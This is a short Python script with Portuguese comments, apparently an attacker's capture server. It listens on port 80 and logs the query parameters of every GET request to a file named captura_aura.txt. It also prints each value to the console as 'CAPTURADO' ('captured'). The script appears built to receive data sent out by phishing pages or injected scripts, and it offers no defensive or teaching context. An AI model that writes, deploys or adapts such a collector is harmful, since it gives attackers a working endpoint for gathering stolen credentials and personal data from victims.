from http.server import HTTPServer, SimpleHTTPRequestHandler
import urllib.parse
import datetime
print("on-line")
class AuraHandler(SimpleHTTPRequestHandler):
    def do_GET(self):
        # Captura os dados da URL
        parsed_path = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(parsed_path.query)
        
        if params:
            with open("captura_aura.txt", "a") as f:
                log_entry = f"\n--- Nova Captura: {datetime.datetime.now()} ---\n"
                for key, value in params.items():
                    data = f"{key.replace('log_', '').upper()}: {value[0]}\n"
                    print(f"\033[92m[+] CAPTURADO: {data}\033[0m", end="")
                    log_entry += data
                f.write(log_entry)
        
        return super().do_GET()

port = 80
server = HTTPServer(('0.0.0.0', port), AuraHandler)
print(f"\033[94m[*] Servidor Aura Security Ativo na porta {port}...\033[0m")
server.serve_forever()
